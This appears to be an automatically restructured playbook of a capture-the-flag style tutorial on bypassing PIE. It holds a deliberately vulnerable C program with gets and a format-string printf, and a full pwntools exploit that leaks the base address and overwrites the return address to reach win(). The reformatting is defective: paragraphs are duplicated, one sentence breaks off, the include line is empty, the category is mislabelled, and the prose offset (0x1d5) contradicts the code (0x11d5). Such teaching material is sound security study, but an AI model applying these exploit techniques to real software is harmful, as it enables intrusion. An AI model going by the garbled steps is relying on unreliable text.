# PIE Bypass

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7DA2AC3AD359B778`
> Repository: ir0nstone/cybersec-notes
> Original path: binexp/stack/pie/pie-bypass.md
> Source: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/stack/pie/pie-bypass.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

{% file src="../../../.gitbook/assets/pie-fmtstr.zip" caption="PIE + Format String - 32-bit" %} Unlike last time, we don't get given a function. We'll have to leak it with format strings.

## Concept

{% file src="../../../.gitbook/assets/pie-fmtstr.zip" caption="PIE + Format String - 32-bit" %} Unlike last time, we don't get given a function. We'll have to leak it with format strings.

## Objective

Reproduce the documented solution for PIE Bypass and recover the flag.

## Prerequisites

- As last time, first we set everything up.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- The Source
- Analysis
- PIE Leak
- PIE Leak (command 2)

## Tools

python, pwntools, strings, file, radare2

## Phases

### exploitation: The Source

{% file src="../../../.gitbook/assets/pie-fmtstr.zip" caption="PIE + Format String - 32-bit" %} Unlike last time, we don't get given a function. We'll have to leak it with format strings.

```c
#include 

void vuln() {
    char buffer[20];

    printf("What's your name?\n");
    gets(buffer);
    
    printf("Nice to meet you ");
    printf(buffer);
    printf("\n");

    puts("What's your message?");

    gets(buffer);
}

int main() {
    vuln();

    return 0;
}

void win() {
    puts("PIE bypassed! Great job :D");
}
```

### analysis: Analysis

Everything's as we expect.

**Expected:** $ ./vuln-32 

What's your name?
%p
Nice to meet you 0xf7f6d080
What's your message?
hello

### analysis: PIE Leak

Now we just need a leak. Let's try a few offsets. 3rd one looks like a binary address, let's check the difference between the 3rd leak and the base address in radare2. Set a breakpoint somewhere after the format string leak \(doesn't really matter where\). We can see the base address is 0x565ef000 and the leaked value is 0x565f01d5. Therefore, subtracting 0x1d5 from the leaked address should give us the binary. Let's leak the value and get the base address. Now we just need to send the exploit p

```python
p.recvuntil('name?\n')
p.sendline('%3$p')

p.recvuntil('you ')
elf_leak = int(p.recvline(), 16)

elf.address = elf_leak - 0x11d5
log.success(f'PIE base: {hex(elf.address)}') # not required, but a nice check
```

**Expected:** $ ./vuln-32 
What's your name?
%p %p %p %p %p
Nice to meet you 0xf7eee080 (nil) 0x565d31d5 0xf7eb13fc 0x1
...
$ r2 -d -A vuln-32 

Process with PID 5548 started...
= attach 5548 5548
bin.baddr 0x565ef000
0x565f01c9]> db 0x565f0234
[0x565f01c9]> dc
What's your name?
%3$p
Nice to meet you 0x565f01d5

### analysis: PIE Leak (command 2)

Now we just need a leak. Let's try a few offsets. 3rd one looks like a binary address, let's check the difference between the 3rd leak and the base address in radare2. Set a breakpoint somewhere after the format string leak \(doesn't really matter where\). We can see the base address is 0x565ef000 and the leaked value is 0x565f01d5. Therefore, subtracting 0x1d5 from the leaked address should give us the binary. Let's leak the value and get the base address. Now we just need to send the exploit p

```python
payload = b'A' * 32
payload += p32(elf.sym['win'])

p.recvuntil('message?\n')
p.sendline(payload)

print(p.clean().decode())
```

**Expected:** $ ./vuln-32 
What's your name?
%p %p %p %p %p
Nice to meet you 0xf7eee080 (nil) 0x565d31d5 0xf7eb13fc 0x1
...
$ r2 -d -A vuln-32 

Process with PID 5548 started...
= attach 5548 5548
bin.baddr 0x565ef000
0x565f01c9]> db 0x565f0234
[0x565f01c9]> dc
What's your name?
%3$p
Nice to meet you 0x565f01d5

### exploitation: Final Exploit

Perform the documented Final Exploit step.

```python
from pwn import *

elf = context.binary = ELF('./vuln-32')
p = process()

p.recvuntil('name?\n')
p.sendline('%3$p')

p.recvuntil('you ')
elf_leak = int(p.recvline(), 16)

elf.address = elf_leak - 0x11d5
log.success(f'PIE base: {hex(elf.address)}')

payload = b'A' * 32
payload += p32(elf.sym['win'])

p.recvuntil('message?\n')
p.sendline(payload)

print(p.clean().decode())
```

## Source

- Repository: `ir0nstone/cybersec-notes`
- Path: `binexp/stack/pie/pie-bypass.md`
- Commit: `9606cbb4d8cbef2cc7f33cc85e3391d218e576fa`
- URL: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/stack/pie/pie-bypass.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
